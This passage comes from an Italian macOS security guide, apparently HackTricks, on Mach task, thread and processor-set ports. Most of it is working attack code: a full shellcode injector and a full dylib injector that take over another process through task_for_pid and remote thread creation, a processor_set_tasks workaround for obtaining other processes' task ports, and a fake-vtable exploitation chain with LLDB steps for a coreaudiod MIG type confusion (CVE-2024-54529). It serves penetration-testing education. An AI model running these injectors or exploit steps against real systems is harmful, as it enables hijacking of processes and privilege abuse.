- Chiama `mach_task_self()` per **ottenere il nome** di questa porta per il task chiamante. Questa porta viene **ereditata** solo attraverso **`exec()`**; un nuovo task creato con `fork()` ottiene una nuova porta task (come caso particolare, un task ottiene anche una nuova porta task dopo `exec()` in un binario suid). L’unico modo per avviare un task e ottenerne la porta consiste nell’eseguire la ["danza dello scambio delle porte"](https://robert.sesek.com/2014/1/changes_to_xnu_mach_ipc.html) durante un `fork()`.
- Ecco le restrizioni per accedere alla porta (da `macos_task_policy` nel binario `AppleMobileFileIntegrity`):
  - Se l’app ha l’**entitlement `com.apple.security.get-task-allow`**, i processi dello **stesso utente possono accedere alla porta task** (spesso aggiunto da Xcode per il debug). Il processo di **notarizzazione** non lo consentirà nelle versioni di produzione.
  - Le app con l’entitlement **`com.apple.system-task-ports`** possono ottenere la **porta task di qualsiasi** processo, tranne il kernel. Nelle versioni precedenti si chiamava **`task_for_pid-allow`**. Viene concesso solo alle applicazioni Apple.
  - **Root può accedere alle porte task** delle applicazioni **non** compilate con un runtime **rafforzato** (e non di Apple).

**La porta name del task:** Una versione senza privilegi del _task port_. Fa riferimento al task, ma non consente di controllarlo. L’unica cosa che sembra essere disponibile tramite essa è `task_info()`.

### <span class="translation-source-anchor" id="thread-ports"></span>Porte dei thread

Anche i thread hanno porte associate, visibili dal task che chiama **`task_threads`** e dal processore tramite `processor_set_threads`. Un diritto SEND alla porta del thread consente di usare le funzioni del sottosistema `thread_act`, come:

- `thread_terminate`
- `thread_[get/set]_state`
- `act_[get/set]_state`
- `thread_[suspend/resume]`
- `thread_info`
- ...

Qualsiasi thread può ottenere questa porta chiamando **`mach_thread_sef`**.

### <span class="translation-source-anchor" id="shellcode-injection-in-thread-via-task-port"></span>Iniezione di shellcode in un thread tramite una porta task

Puoi recuperare dello shellcode da:


{{#ref}}
../../macos-apps-inspecting-debugging-and-fuzzing/arm64-basic-assembly.md
{{#endref}}

{{#tabs}}
{{#tab name="mysleep.m"}}

```objectivec
// clang -framework Foundation mysleep.m -o mysleep
// codesign --entitlements entitlements.plist -s - mysleep

#import <Foundation/Foundation.h>

double performMathOperations() {
    double result = 0;
    for (int i = 0; i < 10000; i++) {
        result += sqrt(i) * tan(i) - cos(i);
    }
    return result;
}

int main(int argc, const char * argv[]) {
    @autoreleasepool {
        NSLog(@"Process ID: %d", [[NSProcessInfo processInfo]
processIdentifier]);
        while (true) {
            [NSThread sleepForTimeInterval:5];

            performMathOperations();  // Silent action

            [NSThread sleepForTimeInterval:5];
        }
    }
    return 0;
}
```

{{#endtab}}

{{#tab name="entitlements.plist"}}

```xml
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>com.apple.security.get-task-allow</key>
    <true/>
</dict>
</plist>
```

{{#endtab}}
{{#endtabs}}

**Compila** il programma precedente e aggiungi gli **entitlements** per poter iniettare codice con lo stesso utente (altrimenti dovrai usare **sudo**).<sup>[[3]](#references)</sup>

<details>

<summary>sc_injector.m</summary>

```objectivec
// gcc -framework Foundation -framework Appkit sc_injector.m -o sc_injector
// Based on https://gist.github.com/knightsc/45edfc4903a9d2fa9f5905f60b02ce5a?permalink_comment_id=2981669
// and on https://newosxbook.com/src.jl?tree=listings&file=inject.c


#import <Foundation/Foundation.h>
#import <AppKit/AppKit.h>
#include <mach/mach_vm.h>
#include <sys/sysctl.h>


#ifdef __arm64__

kern_return_t mach_vm_allocate
(
        vm_map_t target,
        mach_vm_address_t *address,
        mach_vm_size_t size,
        int flags
);

kern_return_t mach_vm_write
(
        vm_map_t target_task,
        mach_vm_address_t address,
        vm_offset_t data,
        mach_msg_type_number_t dataCnt
);


#else
#include <mach/mach_vm.h>
#endif


#define STACK_SIZE 65536
#define CODE_SIZE 128

// ARM64 shellcode that executes touch /tmp/lalala
char injectedCode[] = "\xff\x03\x01\xd1\xe1\x03\x00\x91\x60\x01\x00\x10\x20\x00\x00\xf9\x60\x01\x00\x10\x20\x04\x00\xf9\x40\x01\x00\x10\x20\x08\x00\xf9\x3f\x0c\x00\xf9\x80\x00\x00\x10\xe2\x03\x1f\xaa\x70\x07\x80\xd2\x01\x00\x00\xd4\x2f\x62\x69\x6e\x2f\x73\x68\x00\x2d\x63\x00\x00\x74\x6f\x75\x63\x68\x20\x2f\x74\x6d\x70\x2f\x6c\x61\x6c\x61\x6c\x61\x00";


int inject(pid_t pid){

    task_t remoteTask;

    // Get access to the task port of the process we want to inject into
    kern_return_t kr = task_for_pid(mach_task_self(), pid, &remoteTask);
    if (kr != KERN_SUCCESS) {
        fprintf (stderr, "Unable to call task_for_pid on pid %d: %d. Cannot continue!\n",pid, kr);
        return (-1);
    }
    else{
        printf("Gathered privileges over the task port of process: %d\n", pid);
    }

    // Allocate memory for the stack
    mach_vm_address_t remoteStack64 = (vm_address_t) NULL;
    mach_vm_address_t remoteCode64 = (vm_address_t) NULL;
    kr = mach_vm_allocate(remoteTask, &remoteStack64, STACK_SIZE, VM_FLAGS_ANYWHERE);

    if (kr != KERN_SUCCESS)
    {
        fprintf(stderr,"Unable to allocate memory for remote stack in thread: Error %s\n", mach_error_string(kr));
        return (-2);
    }
    else
    {

        fprintf (stderr, "Allocated remote stack @0x%llx\n", remoteStack64);
    }

    // Allocate memory for the code
    remoteCode64 = (vm_address_t) NULL;
    kr = mach_vm_allocate( remoteTask, &remoteCode64, CODE_SIZE, VM_FLAGS_ANYWHERE );

    if (kr != KERN_SUCCESS)
    {
        fprintf(stderr,"Unable to allocate memory for remote code in thread: Error %s\n", mach_error_string(kr));
        return (-2);
    }


    // Write the shellcode to the allocated memory
    kr = mach_vm_write(remoteTask,                   // Task port
	                   remoteCode64,                 // Virtual Address (Destination)
	                   (vm_address_t) injectedCode,  // Source
	                    0xa9);                       // Length of the source


    if (kr != KERN_SUCCESS)
    {
	fprintf(stderr,"Unable to write remote thread memory: Error %s\n", mach_error_string(kr));
	return (-3);
    }


    // Set the permissions on the allocated code memory
    kr  = vm_protect(remoteTask, remoteCode64, 0x70, FALSE, VM_PROT_READ | VM_PROT_EXECUTE);

    if (kr != KERN_SUCCESS)
    {
	fprintf(stderr,"Unable to set memory permissions for remote thread's code: Error %s\n", mach_error_string(kr));
	return (-4);
    }

    // Set the permissions on the allocated stack memory
    kr  = vm_protect(remoteTask, remoteStack64, STACK_SIZE, TRUE, VM_PROT_READ | VM_PROT_WRITE);

    if (kr != KERN_SUCCESS)
    {
	fprintf(stderr,"Unable to set memory permissions for remote thread's stack: Error %s\n", mach_error_string(kr));
	return (-4);
    }

    // Create thread to run shellcode
    struct arm_unified_thread_state remoteThreadState64;
    thread_act_t         remoteThread;

    memset(&remoteThreadState64, '\0', sizeof(remoteThreadState64) );

    remoteStack64 += (STACK_SIZE / 2); // this is the real stack
        //remoteStack64 -= 8;  // need alignment of 16

    const char* p = (const char*) remoteCode64;

    remoteThreadState64.ash.flavor = ARM_THREAD_STATE64;
    remoteThreadState64.ash.count = ARM_THREAD_STATE64_COUNT;
    remoteThreadState64.ts_64.__pc = (u_int64_t) remoteCode64;
    remoteThreadState64.ts_64.__sp = (u_int64_t) remoteStack64;

    printf ("Remote Stack 64  0x%llx, Remote code is %p\n", remoteStack64, p );

    kr = thread_create_running(remoteTask, ARM_THREAD_STATE64, // ARM_THREAD_STATE64,
    (thread_state_t) &remoteThreadState64.ts_64, ARM_THREAD_STATE64_COUNT , &remoteThread );

    if (kr != KERN_SUCCESS) {
        fprintf(stderr,"Unable to create remote thread: error %s", mach_error_string (kr));
        return (-3);
    }

    return (0);
}

pid_t pidForProcessName(NSString *processName) {
    NSArray *arguments = @[@"pgrep", processName];
    NSTask *task = [[NSTask alloc] init];
    [task setLaunchPath:@"/usr/bin/env"];
    [task setArguments:arguments];

    NSPipe *pipe = [NSPipe pipe];
    [task setStandardOutput:pipe];

    NSFileHandle *file = [pipe fileHandleForReading];

    [task launch];

    NSData *data = [file readDataToEndOfFile];
    NSString *string = [[NSString alloc] initWithData:data encoding:NSUTF8StringEncoding];

    return (pid_t)[string integerValue];
}

BOOL isStringNumeric(NSString *str) {
    NSCharacterSet* nonNumbers = [[NSCharacterSet decimalDigitCharacterSet] invertedSet];
    NSRange r = [str rangeOfCharacterFromSet: nonNumbers];
    return r.location == NSNotFound;
}

int main(int argc, const char * argv[]) {
    @autoreleasepool {
        if (argc < 2) {
            NSLog(@"Usage: %s <pid or process name>", argv[0]);
            return 1;
        }

        NSString *arg = [NSString stringWithUTF8String:argv[1]];
        pid_t pid;

        if (isStringNumeric(arg)) {
            pid = [arg intValue];
        } else {
            pid = pidForProcessName(arg);
            if (pid == 0) {
                NSLog(@"Error: Process named '%@' not found.", arg);
                return 1;
            }
            else{
                printf("Found PID of process '%s': %d\n", [arg UTF8String], pid);
            }
        }

        inject(pid);
    }

    return 0;
}
```

</details>

```bash
gcc -framework Foundation -framework Appkit sc_inject.m -o sc_inject
./inject <pi or string>
```

> [!TIP]
> Affinché funzioni su iOS, è necessario l’entitlement `dynamic-codesigning` per poter rendere eseguibile una memoria scrivibile.

### <span class="translation-source-anchor" id="dylib-injection-in-thread-tramite-task-port"></span><span class="translation-source-anchor" id="dylib-injection-in-thread-via-task-port"></span>Iniezione di dylib in un thread tramite porta Task

In macOS i **thread** possono essere manipolati tramite **Mach** oppure usando l’api `pthread` di **posix**. Il thread che abbiamo generato nell’iniezione precedente è stato generato usando l’api Mach, quindi **non è conforme a posix**.

È stato possibile **iniettare un semplice shellcode** per eseguire un comando perché **non era necessario che fosse conforme alle api posix**, ma solo a Mach. **Le iniezioni più complesse** richiederebbero che anche il **thread** fosse **conforme a posix**.

Pertanto, per **migliorare il thread**, dovrebbe chiamare **`pthread_create_from_mach_thread`**, che **creerà un pthread valido**. Questo nuovo pthread potrebbe quindi **chiamare dlopen** per **caricare una dylib** dal sistema, così, invece di scrivere nuovo shellcode per eseguire azioni diverse, è possibile caricare librerie personalizzate.<sup>[[2]](#references)</sup>

Puoi trovare **dylib di esempio** in (ad esempio, quella che genera un log a cui poi puoi metterti in ascolto):


{{#ref}}
../macos-library-injection/macos-dyld-hijacking-and-dyld_insert_libraries.md
{{#endref}}

<details>

<summary>dylib_injector.m</summary>

```objectivec
// gcc -framework Foundation -framework Appkit dylib_injector.m -o dylib_injector
// Based on http://newosxbook.com/src.jl?tree=listings&file=inject.c
#include <dlfcn.h>
#include <stdio.h>
#include <unistd.h>
#include <sys/types.h>
#include <mach/mach.h>
#include <mach/error.h>
#include <errno.h>
#include <stdlib.h>
#include <sys/sysctl.h>
#include <sys/mman.h>

#include <sys/stat.h>
#include <pthread.h>


#ifdef __arm64__
//#include "mach/arm/thread_status.h"

// Apple says: mach/mach_vm.h:1:2: error: mach_vm.h unsupported
// And I say, bullshit.
kern_return_t mach_vm_allocate
(
        vm_map_t target,
        mach_vm_address_t *address,
        mach_vm_size_t size,
        int flags
);

kern_return_t mach_vm_write
(
        vm_map_t target_task,
        mach_vm_address_t address,
        vm_offset_t data,
        mach_msg_type_number_t dataCnt
);


#else
#include <mach/mach_vm.h>
#endif


#define STACK_SIZE 65536
#define CODE_SIZE 128


char injectedCode[] =

    // "\x00\x00\x20\xd4" // BRK X0     ; // useful if you need a break :)

    // Call pthread_set_self

    "\xff\x83\x00\xd1" // SUB SP, SP, #0x20         ; Allocate 32 bytes of space on the stack for local variables
    "\xFD\x7B\x01\xA9" // STP X29, X30, [SP, #0x10] ; Save frame pointer and link register on the stack
    "\xFD\x43\x00\x91" // ADD X29, SP, #0x10        ; Set frame pointer to current stack pointer
    "\xff\x43\x00\xd1" // SUB SP, SP, #0x10         ; Space for the
    "\xE0\x03\x00\x91" // MOV X0, SP                ; (arg0)Store in the stack the thread struct
    "\x01\x00\x80\xd2" // MOVZ X1, 0                ; X1 (arg1) = 0;
    "\xA2\x00\x00\x10" // ADR X2, 0x14              ; (arg2)12bytes from here, Address where the new thread should start
    "\x03\x00\x80\xd2" // MOVZ X3, 0                ; X3 (arg3) = 0;
    "\x68\x01\x00\x58" // LDR X8, #44               ; load address of PTHRDCRT (pthread_create_from_mach_thread)
    "\x00\x01\x3f\xd6" // BLR X8                    ; call pthread_create_from_mach_thread
    "\x00\x00\x00\x14" // loop: b loop              ; loop forever

    // Call dlopen with the path to the library
    "\xC0\x01\x00\x10"  // ADR X0, #56  ; X0 => "LIBLIBLIB...";
    "\x68\x01\x00\x58"  // LDR X8, #44 ; load DLOPEN
    "\x01\x00\x80\xd2"  // MOVZ X1, 0 ; X1 = 0;
    "\x29\x01\x00\x91"  // ADD   x9, x9, 0  - I left this as a nop
    "\x00\x01\x3f\xd6"  // BLR X8     ; do dlopen()

    // Call pthread_exit
    "\xA8\x00\x00\x58"  // LDR X8, #20 ; load PTHREADEXT
    "\x00\x00\x80\xd2"  // MOVZ X0, 0 ; X1 = 0;
    "\x00\x01\x3f\xd6"  // BLR X8     ; do pthread_exit

    "PTHRDCRT"  // <-
    "PTHRDEXT"  // <-
    "DLOPEN__"  // <-
    "LIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIB"
    "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00"
    "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00"
    "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00"
    "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00"
    "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" ;




int inject(pid_t pid, const char *lib) {

    task_t remoteTask;
    struct stat buf;

    // Check if the library exists
    int rc = stat (lib, &buf);

    if (rc != 0)
    {
        fprintf (stderr, "Unable to open library file %s (%s) - Cannot inject\n", lib,strerror (errno));
        //return (-9);
    }

    // Get access to the task port of the process we want to inject into
    kern_return_t kr = task_for_pid(mach_task_self(), pid, &remoteTask);
    if (kr != KERN_SUCCESS) {
        fprintf (stderr, "Unable to call task_for_pid on pid %d: %d. Cannot continue!\n",pid, kr);
        return (-1);
    }
    else{
        printf("Gathered privileges over the task port of process: %d\n", pid);
    }

    // Allocate memory for the stack
    mach_vm_address_t remoteStack64 = (vm_address_t) NULL;
    mach_vm_address_t remoteCode64 = (vm_address_t) NULL;
    kr = mach_vm_allocate(remoteTask, &remoteStack64, STACK_SIZE, VM_FLAGS_ANYWHERE);

    if (kr != KERN_SUCCESS)
    {
        fprintf(stderr,"Unable to allocate memory for remote stack in thread: Error %s\n", mach_error_string(kr));
        return (-2);
    }
    else
    {

        fprintf (stderr, "Allocated remote stack @0x%llx\n", remoteStack64);
    }

    // Allocate memory for the code
    remoteCode64 = (vm_address_t) NULL;
    kr = mach_vm_allocate( remoteTask, &remoteCode64, CODE_SIZE, VM_FLAGS_ANYWHERE );

    if (kr != KERN_SUCCESS)
    {
        fprintf(stderr,"Unable to allocate memory for remote code in thread: Error %s\n", mach_error_string(kr));
        return (-2);
    }


    // Patch shellcode

    int i = 0;
    char *possiblePatchLocation = (injectedCode );
    for (i = 0 ; i < 0x100; i++)
    {

        // Patching is crude, but works.
        //
        extern void *_pthread_set_self;
        possiblePatchLocation++;


        uint64_t addrOfPthreadCreate = dlsym ( RTLD_DEFAULT, "pthread_create_from_mach_thread"); //(uint64_t) pthread_create_from_mach_thread;
        uint64_t addrOfPthreadExit = dlsym (RTLD_DEFAULT, "pthread_exit"); //(uint64_t) pthread_exit;
        uint64_t addrOfDlopen = (uint64_t) dlopen;

        if (memcmp (possiblePatchLocation, "PTHRDEXT", 8) == 0)
        {
            memcpy(possiblePatchLocation, &addrOfPthreadExit,8);
            printf ("Pthread exit  @%llx, %llx\n", addrOfPthreadExit, pthread_exit);
        }

        if (memcmp (possiblePatchLocation, "PTHRDCRT", 8) == 0)
        {
            memcpy(possiblePatchLocation, &addrOfPthreadCreate,8);
            printf ("Pthread create from mach thread @%llx\n", addrOfPthreadCreate);
        }

        if (memcmp(possiblePatchLocation, "DLOPEN__", 6) == 0)
        {
            printf ("DLOpen @%llx\n", addrOfDlopen);
            memcpy(possiblePatchLocation, &addrOfDlopen, sizeof(uint64_t));
        }

        if (memcmp(possiblePatchLocation, "LIBLIBLIB", 9) == 0)
        {
            strcpy(possiblePatchLocation, lib );
        }
    }

	// Write the shellcode to the allocated memory
    kr = mach_vm_write(remoteTask,                   // Task port
	                   remoteCode64,                 // Virtual Address (Destination)
	                   (vm_address_t) injectedCode,  // Source
	                    0xa9);                       // Length of the source


    if (kr != KERN_SUCCESS)
    {
        fprintf(stderr,"Unable to write remote thread memory: Error %s\n", mach_error_string(kr));
        return (-3);
    }


    // Set the permissions on the allocated code memory
    kr  = vm_protect(remoteTask, remoteCode64, 0x70, FALSE, VM_PROT_READ | VM_PROT_EXECUTE);

    if (kr != KERN_SUCCESS)
    {
        fprintf(stderr,"Unable to set memory permissions for remote thread's code: Error %s\n", mach_error_string(kr));
        return (-4);
    }

    // Set the permissions on the allocated stack memory
    kr  = vm_protect(remoteTask, remoteStack64, STACK_SIZE, TRUE, VM_PROT_READ | VM_PROT_WRITE);

    if (kr != KERN_SUCCESS)
    {
        fprintf(stderr,"Unable to set memory permissions for remote thread's stack: Error %s\n", mach_error_string(kr));
        return (-4);
    }


    // Create thread to run shellcode
    struct arm_unified_thread_state remoteThreadState64;
    thread_act_t         remoteThread;

    memset(&remoteThreadState64, '\0', sizeof(remoteThreadState64) );

    remoteStack64 += (STACK_SIZE / 2); // this is the real stack
        //remoteStack64 -= 8;  // need alignment of 16

    const char* p = (const char*) remoteCode64;

    remoteThreadState64.ash.flavor = ARM_THREAD_STATE64;
    remoteThreadState64.ash.count = ARM_THREAD_STATE64_COUNT;
    remoteThreadState64.ts_64.__pc = (u_int64_t) remoteCode64;
    remoteThreadState64.ts_64.__sp = (u_int64_t) remoteStack64;

    printf ("Remote Stack 64  0x%llx, Remote code is %p\n", remoteStack64, p );

    kr = thread_create_running(remoteTask, ARM_THREAD_STATE64, // ARM_THREAD_STATE64,
    (thread_state_t) &remoteThreadState64.ts_64, ARM_THREAD_STATE64_COUNT , &remoteThread );

    if (kr != KERN_SUCCESS) {
        fprintf(stderr,"Unable to create remote thread: error %s", mach_error_string (kr));
        return (-3);
    }

    return (0);
}



int main(int argc, const char * argv[])
{
    if (argc < 3)
	{
		fprintf (stderr, "Usage: %s _pid_ _action_\n", argv[0]);
		fprintf (stderr, "   _action_: path to a dylib on disk\n");
		exit(0);
	}

    pid_t pid = atoi(argv[1]);
    const char *action = argv[2];
    struct stat buf;

    int rc = stat (action, &buf);
    if (rc == 0) inject(pid,action);
    else
    {
        fprintf(stderr,"Dylib not found\n");
    }

}
```

</details>

```bash
gcc -framework Foundation -framework Appkit dylib_injector.m -o dylib_injector
./inject <pid-of-mysleep> </path/to/lib.dylib>
```

### <span class="translation-source-anchor" id="thread-hijacking-tramite-task-port"></span><span class="translation-source-anchor" id="thread-hijacking-via-task-port"></span>Dirottamento di un thread tramite porta task <a href="#step-1-thread-hijacking" id="step-1-thread-hijacking"></a>

Con questa tecnica viene dirottato un thread del processo:


{{#ref}}
macos-thread-injection-via-task-port.md
{{#endref}}

### <span class="translation-source-anchor" id="rilevamento-di-task-port-injection"></span><span class="translation-source-anchor" id="task-port-injection-detection"></span>Rilevamento dell’iniezione tramite porta task

Quando si chiama `task_for_pid` o `thread_create_*`, viene incrementato un contatore nella struct task del kernel, a cui è possibile accedere dalla modalità utente chiamando task_info(task, TASK_EXTMOD_INFO, ...)

## <span class="translation-source-anchor" id="exception-ports"></span>Porte delle eccezioni

Quando si verifica un’eccezione in un thread, questa viene inviata alla porta delle eccezioni designata per il thread. Se il thread non la gestisce, viene inviata alle porte delle eccezioni del task. Se il task non la gestisce, viene inviata alla porta host, gestita da launchd (dove verrà riconosciuta). Questa procedura è chiamata triage delle eccezioni.

Tieni presente che, alla fine, se il report non viene gestito correttamente, di solito finirà per essere gestito dal demone ReportCrash. Tuttavia, è possibile che un altro thread dello stesso task gestisca l’eccezione: è ciò che fanno strumenti di segnalazione dei crash come `PLCreashReporter`.

## <span class="translation-source-anchor" id="other-objects"></span>Altri oggetti

### Clock

Qualsiasi utente può accedere alle informazioni dell’orologio, ma per impostare l’ora o modificare altre impostazioni è necessario essere root.

Per ottenere informazioni è possibile chiamare funzioni del sottosistema `clock`, come `clock_get_time`, `clock_get_attributtes` o `clock_alarm`\
Per modificare i valori si può usare il sottosistema `clock_priv`, con funzioni come `clock_set_time` e `clock_set_attributes`

### <span class="translation-source-anchor" id="processors-e-processor-set"></span><span class="translation-source-anchor" id="processors-and-processor-set"></span>Processori e set di processori

Le API dei processori consentono di controllare un singolo processore logico tramite funzioni come `processor_start`, `processor_exit`, `processor_info` e `processor_get_assignment`.

Inoltre, le API dei **set di processori** offrono un modo per raggruppare più processori. È possibile recuperare il set di processori predefinito chiamando **`processor_set_default`**.\
Ecco alcune API interessanti per interagire con il set di processori:

- `processor_set_statistics`
- `processor_set_tasks`: restituisce un array di diritti di invio per tutti i task all’interno del set di processori
- `processor_set_threads`: restituisce un array di diritti di invio per tutti i thread all’interno del set di processori
- `processor_set_stack_usage`
- `processor_set_info`

Come menzionato in [**questo post**](https://reverse.put.as/2014/05/05/about-the-processor_set_tasks-access-to-kernel-memory-vulnerability/), in passato questo consentiva di aggirare la protezione menzionata in precedenza per ottenere le porte task di altri processi e controllarli chiamando **`processor_set_tasks`** e ottenendo una porta host su ogni processo.<sup>[[10]](#references)</sup>\
Oggi è necessario essere root per usare quella funzione, ed è protetta, quindi sarà possibile ottenere queste porte solo sui processi non protetti.<sup>[[10]](#references)</sup>

Puoi provarla con:

<details>

<summary><strong>Codice di processor_set_tasks</strong></summary>

````c
// Main part of the code from https://newosxbook.com/articles/PST2.html
//gcc ./port_pid.c -o port_pid

#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
#include <sys/sysctl.h>
#include <libproc.h>
#include <mach/mach.h>
#include <errno.h>
#include <string.h>
#include <mach/exception_types.h>
#include <mach/mach_host.h>
#include <mach/host_priv.h>
#include <mach/processor_set.h>
#include <mach/mach_init.h>
#include <mach/mach_port.h>
#include <mach/vm_map.h>
#include <mach/task.h>
#include <mach/task_info.h>
#include <mach/mach_traps.h>
#include <mach/mach_error.h>
#include <mach/thread_act.h>
#include <mach/thread_info.h>
#include <mach-o/loader.h>
#include <mach-o/nlist.h>
#include <sys/ptrace.h>

mach_port_t task_for_pid_workaround(int Pid)
{

  host_t        myhost = mach_host_self(); // host self is host priv if you're root anyway..
  mach_port_t   psDefault;
  mach_port_t   psDefault_control;

  task_array_t  tasks;
  mach_msg_type_number_t numTasks;
  int i;

   thread_array_t       threads;
   thread_info_data_t   tInfo;

  kern_return_t kr;

  kr = processor_set_default(myhost, &psDefault);

  kr = host_processor_set_priv(myhost, psDefault, &psDefault_control);
 if (kr != KERN_SUCCESS) { fprintf(stderr, "host_processor_set_priv failed with error %x\n", kr);
         mach_error("host_processor_set_priv",kr); exit(1);}

  printf("So far so good\n");

  kr = processor_set_tasks(psDefault_control, &tasks, &numTasks);
  if (kr != KERN_SUCCESS) { fprintf(stderr,"processor_set_tasks failed with error %x\n",kr); exit(1); }

  for (i = 0; i < numTasks; i++)
        {
                int pid;
                pid_for_task(tasks[i], &pid);
                printf("TASK %d PID :%d\n", i,pid);
				char pathbuf[PROC_PIDPATHINFO_MAXSIZE];
				if (proc_pidpath(pid, pathbuf, sizeof(pathbuf)) > 0) {
					printf("Command line: %s\n", pathbuf);
				} else {
					printf("proc_pidpath failed: %s\n", strerror(errno));
				}
            if (pid == Pid){
                printf("Found\n");
                return (tasks[i]);
            }
        }

   return (MACH_PORT_NULL);
} // end workaround



int main(int argc, char *argv[]) {
    /*if (argc != 2) {
        fprintf(stderr, "Usage: %s <PID>\n", argv[0]);
        return 1;
    }

    pid_t pid = atoi(argv[1]);
    if (pid <= 0) {
        fprintf(stderr, "Invalid PID. Please enter a numeric value greater than 0.\n");
        return 1;
    }*/

    int pid = 1;

    task_for_pid_workaround(pid);
    return 0;
}

```
````

</details>

## XPC

### <span class="translation-source-anchor" id="basic-information-1"></span>Informazioni di base

XPC, acronimo di XNU (il kernel utilizzato da macOS) inter-Process Communication, è un framework per la **comunicazione tra processi** su macOS e iOS. XPC fornisce un meccanismo per effettuare **chiamate di metodo sicure e asincrone tra processi diversi** sul sistema. Fa parte del paradigma di sicurezza di Apple e consente la **creazione di applicazioni con privilegi separati**, in cui ogni **componente** viene eseguito con **solo le autorizzazioni necessarie** per svolgere il proprio compito, limitando così i potenziali danni causati da un processo compromesso.

Per ulteriori informazioni su come funziona questa **comunicazione** e su come **potrebbe essere vulnerabile**, consulta:


{{#ref}}
macos-xpc/
{{#endref}}

## MIG - Mach Interface Generator

MIG è stato creato per **semplificare il processo di creazione del codice Mach IPC**. Questo perché gran parte del lavoro necessario per programmare RPC consiste nelle stesse operazioni (impacchettare gli argomenti, inviare il messaggio, spacchettare i dati nel server...).

MIG **genera fondamentalmente il codice necessario** affinché server e client possano comunicare sulla base di una determinata definizione (in IDL -Interface Definition Language-). Anche se il codice generato è poco elegante, uno sviluppatore dovrà solo importarlo e il suo codice sarà molto più semplice di prima.

Per ulteriori informazioni, consulta:


{{#ref}}
macos-mig-mach-interface-generator.md
{{#endref}}

## <span class="translation-source-anchor" id="mig-handler-type-confusion---fake-vtable-pointer-chain-hijack"></span>Confusione del tipo di handler MIG -> dirottamento di una catena di puntatori vtable fittizia

Se un handler MIG **recupera un oggetto C++ tramite un ID fornito dal messaggio Mach** (ad esempio, da una Object Map interna) e poi **presume che sia di un determinato tipo concreto senza convalidarne il tipo dinamico effettivo**, le successive chiamate virtuali possono essere instradate tramite puntatori controllati dall’attaccante. Nel servizio `com.apple.audio.audiohald` di `coreaudiod` (CVE-2024-54529), `_XIOContext_Fetch_Workgroup_Port` utilizzava l’oggetto `HALS_Object` recuperato come `ioct` ed eseguiva una chiamata vtable tramite:<sup>[[9]](#references)</sup>

```asm
mov rax, qword ptr [rdi]
call qword ptr [rax + 0x168]  ; indirect call through vtable slot
```

Poiché `rax` deriva da **dereferenziazioni multiple**, lo sfruttamento richiede una catena di puntatori strutturata anziché una singola sovrascrittura. Una disposizione funzionante:

1. Nell’**oggetto heap confuso** (trattato come `ioct`), inserisci un **puntatore a +0x68** che punti a memoria controllata dall’attaccante.
2. In quella memoria controllata, inserisci un **puntatore a +0x0** che punti a una **vtable falsa**.
3. Nella vtable falsa, scrivi il **target della chiamata a +0x168**, in modo che il gestore salti al codice scelto dall’attaccante quando dereferenzia `[rax+0x168]`.

Concettualmente:

```
HALS_Object + 0x68  -> controlled_object
*(controlled_object + 0x0) -> fake_vtable
*(fake_vtable + 0x168)     -> RIP target
```

### <span class="translation-source-anchor" id="lldb-triage-to-anchor-the-gadget"></span>Triage con LLDB per individuare il gadget

1. **Imposta un breakpoint sull’handler che genera il fault** (o su `mach_msg`/`dispatch_mig_server`) e attiva il crash per confermare la catena di dispatch (`HALB_MIGServer_server -> dispatch_mig_server -> _XIOContext_Fetch_Workgroup_Port`).
2. Nel frame del crash, disassembla per acquisire l’**offset dello slot della chiamata indiretta** (`call qword ptr [rax + 0x168]`).
3. Esamina i registri/la memoria per verificare da dove provengono `rdi` (oggetto base) e `rax` (puntatore alla vtable) e se gli offset indicati sopra sono raggiungibili con dati controllati.
4. Usa la mappa degli offset per modellare l’heap secondo la catena **0x68 -> 0x0 -> 0x168** e convertire la confusione di tipo in un hijack affidabile del flusso di controllo all’interno del servizio Mach.

## <span class="translation-source-anchor" id="references"></span>Riferimenti

- [1] [Porte Mach – documentazione di Darling](https://docs.darlinghq.org/internals/macos-specifics/mach-ports.html)
- [2] [Iniezione di codice su macOS – knight.sc](https://knight.sc/malware/2019/03/15/code-injection-on-macos.html)
- [3] [knightsc/inject.c – iniezione di una dylib tramite dlopen in un task Mach remoto (Gist)](https://gist.github.com/knightsc/45edfc4903a9d2fa9f5905f60b02ce5a)
- [4] [Non parlate tutti insieme: elevare i privilegi su macOS tramite spoofing dell’audit token – Sector 7](https://sector7.computest.nl/post/2023-10-xpc-audit-token-spoofing/)
- [5] [XNU — `osfmk/mach/message.h` (strutture e flag dei messaggi Mach)](https://github.com/apple-oss-distributions/xnu/blob/main/osfmk/mach/message.h)
- [6] [XNU — `osfmk/mach/mach_port.defs` (interfaccia MIG per la manipolazione delle porte)](https://github.com/apple-oss-distributions/xnu/blob/main/osfmk/mach/mach_port.defs)
- [7] [XNU — `osfmk/mach/task.defs` (operazioni `task_for_pid`, sulle porte di thread/task)](https://github.com/apple-oss-distributions/xnu/blob/main/osfmk/mach/task.defs)
- [8] [task_get_special_port – manuale MIT Darwin XNU](https://web.mit.edu/darwin/src/modules/xnu/osfmk/man/task_get_special_port.html)
- [9] [Project Zero – Sound Barrier 2](https://projectzero.google/2026/01/sound-barrier-2.html)
- [10] [Informazioni sulla vulnerabilità di accesso alla memoria del kernel di processor_set_tasks() – reverse.put.as](https://reverse.put.as/2014/05/05/about-the-processor_set_tasks-access-to-kernel-memory-vulnerability/)
- [11] [XNU — `osfmk/ipc/ipc_port.h` (diritti sulle porte e dettagli interni)](https://github.com/apple-oss-distributions/xnu/blob/main/osfmk/ipc/ipc_port.h)

{{#include ../../../../banners/hacktricks-training.md}}
